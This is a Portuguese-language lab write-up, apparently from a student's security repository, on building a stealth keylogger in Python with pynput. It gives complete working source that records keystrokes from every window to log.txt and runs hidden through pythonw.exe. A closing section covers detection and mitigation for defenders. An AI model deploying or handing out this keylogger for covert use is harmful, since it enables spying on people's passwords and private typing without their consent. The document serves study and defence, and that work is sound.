# Lab 13 - Simulação de Keylogger Furtivo Local com Python (`pynput` e `.pyw`)

**Autor:** Anderson Yamashita Correa  
**Repositório:** `labs-seguranca-informacao`  
**Ambiente:** Windows 10/11 | Visual Studio Code | PowerShell | Python 3  
**Biblioteca Principal:** `pynput`

---

## ⚠️ Aviso Ético e Legal

Este laboratório foi desenvolvido estritamente para fins educacionais, estudo de segurança defensiva (Blue Team / SOC) e análise de comportamento de ameaças (Threat Hunting) em ambiente controlado e autorizado. O monitoramento não autorizado de dispositivos de terceiros é ilegal.

---

## 1. Objetivo do Laboratório

Compreender o funcionamento interno de um **Keylogger** (capturador de teclas) desenvolvido em Python, explorando:
1. Interceptação de eventos de teclado em nível de sistema operacional utilizando a biblioteca `pynput`.
2. Filtragem e tratamento de teclas especiais (modificadores como `Shift`, `Ctrl`, `Alt`, `Caps Lock` e teclas de formatação como `Space`, `Enter`, `Tab`, `Backspace` e `Esc`).
3. Execução furtiva (sem janela de console visível) no Windows por meio da extensão `.pyw` (`pythonw.exe`).
4. Armazenamento estruturado das teclas capturadas em arquivo de texto local (`log.txt`) e análise de indicadores de comprometimento (IoCs) para defesa.

---

## 2. Arquitetura e Funcionamento do Script (`keylogger.pyw`)

O script utiliza o módulo `keyboard` da biblioteca `pynput` para registrar um *listener* (ouvinte) global de eventos de pressionamento de teclas (`on_press`).

### Código-Fonte Implementado

```python
from pynput import keyboard

IGNORAR = {
    keyboard.Key.shift,
    keyboard.Key.shift_r,
    keyboard.Key.ctrl_l,
    keyboard.Key.ctrl_r,
    keyboard.Key.alt_l,
    keyboard.Key.alt_r,
    keyboard.Key.caps_lock,
    keyboard.Key.cmd
}

def on_press(key):
    try:
        # se for uma tecla "normal" (letra, número, simbolo)
        with open("log.txt", "a", encoding="utf-8") as f:
            f.write(key.char)

    except AttributeError:
        with open("log.txt", "a", encoding="utf-8") as f:
            if key == keyboard.Key.space:
                f.write(" ")
            elif key == keyboard.Key.enter:
                f.write("\n")
            elif key == keyboard.Key.tab:
                f.write("\t")
            elif key == keyboard.Key.backspace:
                f.write(" ")
            elif key == keyboard.Key.esc:
                f.write(" [ESC] ")
            elif key in IGNORAR:
                pass
            else:
                f.write(f"[{key}] ")

with keyboard.Listener(on_press=on_press) as listener:
    listener.join()
```

### Detalhamento Técnico

* **Conjunto `IGNORAR`:** Filtra teclas modificadoras que poluiriam a leitura do arquivo de saída sem agregar valor semântico ao texto digitado.
* **Tratamento de Exceção (`try / except AttributeError`):** Teclas alfanuméricas e símbolos possuem o atributo `key.char`. Quando uma tecla especial é pressionada, `key.char` dispara `AttributeError`, direcionando o fluxo para o bloco `except`, onde cada tecla especial é formatada de maneira legível.
* **Extensão `.pyw`:** No Windows, scripts `.pyw` são associados ao executável `pythonw.exe`, que roda o código em segundo plano sem abrir uma janela do Prompt de Comando ou PowerShell, simulando o comportamento silencioso de um artefato malicioso.

---

## 3. Execução e Evidências do Laboratório

### Passo 1: Implementação do Código (`keylogger.pyw`)
O código foi estruturado no Visual Studio Code definindo a lista de teclas ignoradas e o bloco `try` para gravação contínua no arquivo `log.txt` com codificação `utf-8`.

### Passo 2: Tratamento de Teclas Especiais e Listener
No bloco `except AttributeError`, foram mapeadas teclas de controle (`space`, `enter`, `tab`, `backspace`, `esc`) e inicializado o `keyboard.Listener(on_press=on_press)` com `listener.join()` para manter o processo ativo em memória.

### Passo 3: Execução via Terminal PowerShell
O script foi iniciado no diretório do projeto (`Documents\Keylogger`) por meio do launcher do Python no Windows:

```powershell
py .\keylogger.pyw
```

Ao executar com `.pyw`, o controle retorna imediatamente ao terminal enquanto o processo `pythonw.exe` permanece ativo em segundo plano capturando as entradas.

### Passo 4: Validação da Captura (`log.txt`)
Durante o teste controlado, frases foram digitadas em diferentes janelas (bloco de notas e navegador). O arquivo `log.txt` registrou fielmente os caracteres, espaços, quebras de linha, atalhos e teclas `[ESC]`, comprovando a interceptação em tempo real.

---

## 4. Mitigação e Defesa (Perspectiva Blue Team / SOC)

Para detectar e mitigar ameaças baseadas em keyloggers locais em ambientes corporativos Windows:

1. **Monitoramento de Processos (`Sysmon` / EDR):** Alertar sobre execuções de `pythonw.exe` ou interpretadores de script rodando a partir de diretórios de usuário (`C:\Users\*\Documents`, `AppData`, `Temp`).
2. **Controle de Execução de Aplicações (AppLocker / WDAC):** Restringir a execução de interpretadores Python não assinados ou não homologados em estações de trabalho padrão.
3. **Detecção de API Hooking:** Soluções EDR modernas monitoram chamadas à API do Windows `SetWindowsHookEx` (utilizada internamente pelo `pynput` para capturar eventos globais de teclado).
4. **Análise de Criação de Arquivos:** Criar regras de detecção para processos que realizam escritas frequentes e contínuas em pequenos arquivos de texto ocultos ou em pastas de perfil do usuário.
